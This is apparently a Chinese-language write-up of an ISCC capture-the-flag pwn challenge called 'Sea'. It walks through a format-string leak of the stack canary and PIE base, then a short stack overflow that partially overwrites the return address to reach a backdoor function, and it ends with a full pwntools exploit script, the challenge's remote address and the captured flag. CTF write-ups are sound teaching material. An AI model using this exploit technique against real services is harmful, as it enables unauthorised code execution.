# Pwn1 - Sea

## 题目信息

- 题目名：Sea / 寂静之海
- 类型：Pwn
- 远端：`39.96.193.120:10009`

最终 flag：

```text
ISCC{62d0908f-196e-4fdf-8a42-9c14e56a7347}
```

## 保护检查

本地附件包含 `sea`、`sea_patched`、`libc.so.6` 和 `ld-2.31.so`。`sea_patched` 已经改为使用题目给出的动态链接器和 libc。

![checksec](https://img.meituan.net/poiugc/982ded3e31e6e8de82e4aeeb77caf96c22303.png)

保护情况：

```text
Arch:       amd64-64-little
RELRO:      Partial RELRO
Stack:      Canary found
NX:         NX enabled
PIE:        PIE enabled
SHSTK:      Enabled
IBT:        Enabled
Stripped:   No
```

二进制没有 strip，可以直接看到关键符号：

```text
0000000000001229 T system_reboot_comms
000000000000130d T process_emergency_command
00000000000013cc T main
```

## 后门函数

`system_reboot_comms()` 就是后门函数：

```asm
0000000000001229 <system_reboot_comms>:
    1229: endbr64
    122d: push   rbp
    122e: mov    rbp,rsp
    ...
    1244: lea    rdi,[rip+0xdbd]        # "[+] Comm-Link Re-established..."
    124b: call   puts@plt
    ...
    125f: lea    rdi,[rip+0xddc]        # "cat flag.txt"
    1266: call   system@plt
    126b: mov    edi,0
    1270: call   exit@plt
```

注意实际劫持时跳到 `0x122e`，跳过 `push rbp`。因为我们是从 `ret` 进入该函数，如果执行 `push rbp` 会破坏当前栈布局，导致后续 `leave`/canary 检查不稳定。

## 漏洞点

核心函数是 `process_emergency_command()`：

```asm
135a: lea    rax,[rbp-0x70]
135e: mov    edx,0x7c
1363: mov    rsi,rax
1366: mov    edi,0
136b: call   read@plt
...
1379: lea    rax,[rbp-0x70]
137d: mov    rdi,rax
1385: call   printf@plt
```

这里有两个问题：

1. 栈缓冲区从 `rbp-0x70` 开始，但 `read` 长度是 `0x7c`。
2. 读入内容直接作为 `printf` 的格式串。

因此利用分两步：

1. 第一次输入用格式化字符串泄露 canary 和 PIE 地址。
2. 第二次输入利用 `read` 的短溢出覆盖返回地址低 2 字节，跳到后门函数。

## 栈布局

![stack-layout](https://img.meituan.net/poiugc/615f357e63e16cd30db96230929e756336508.png)

从 `rbp-0x70` 到 canary `rbp-0x8` 的距离是：

```text
0x70 - 0x8 = 0x68
```

所以 payload 结构为：

```text
"A" * 0x68
+ p64(canary)
+ "B" * 8
+ p16(target & 0xffff)
```

`read` 最多读 `0x7c` 字节，刚好能覆盖返回地址低 2 字节：

```text
0x68 + 8 + 8 + 2 = 0x7a
```

## 泄露位置

本地枚举格式化字符串参数后，可以确定：

- `%21$p` 泄露 canary
- `%23$p` 泄露 `main` 调用 `process_emergency_command()` 后的返回地址，即 `main+0x2f = 0x13fb`

泄露示例：

![leak](https://img.meituan.net/poiugc/d03ab1f9ccd3ec31b0ce3fc0aebf09ff22648.png)

计算 PIE：

```python
canary = int(leak_21, 16)
main_ret = int(leak_23, 16)
pie_base = main_ret - 0x13FB
target = pie_base + 0x122E
```

为什么只覆盖低 2 字节可行：

- 泄露的返回地址是 `pie_base + 0x13fb`
- 目标地址是 `pie_base + 0x122e`
- 二者在同一个 PIE 映射页附近，高位相同
- 只需要把返回地址低 2 字节从 `0x13fb` 改成 `0x122e`

## Exploit

完整脚本见同目录：

```text
exp.py
```

核心代码：

```python
from pwn import *

HOST = "39.96.193.120"
PORT = 10009

io = remote(HOST, PORT)
dollar = bytes([0x24])

io.recvuntil(b"> ")
io.send(b"%21" + dollar + b"p.%23" + dollar + b"p\x00")

leak = io.recvuntil(b"> ")
leak_line = leak.split(b"[Remaining")[0].strip()
canary_s, ret_s = leak_line.split(b".")[:2]

canary = int(canary_s, 16)
main_ret = int(ret_s, 16)
pie_base = main_ret - 0x13FB
target = pie_base + 0x122E

payload = b"A" * 0x68
payload += p64(canary)
payload += b"B" * 8
payload += p16(target & 0xFFFF)

io.send(payload)
io.interactive()
```

执行：

```bash
python3 exp.py
```

成功截图：

![success](https://img.meituan.net/poiugc/b1ebdf04c6f164d28a6ac8915ff99cf326658.png)

输出：

```text
[+] Comm-Link Re-established. Entering Maintenance Shell.
ISCC{62d0908f-196e-4fdf-8a42-9c14e56a7347}
```

## 总结

这题是「格式化字符串泄露 + canary 保护下的短栈溢出 + PIE 低 2 字节覆盖」：

- 格式化字符串解决 canary 和 PIE 泄露。
- `read(0, buf, 0x7c)` 的长度刚好允许覆盖返回地址低 2 字节。
- 后门函数和原返回地址处于同一 PIE 基址下，只需局部覆盖即可 ret2backdoor。
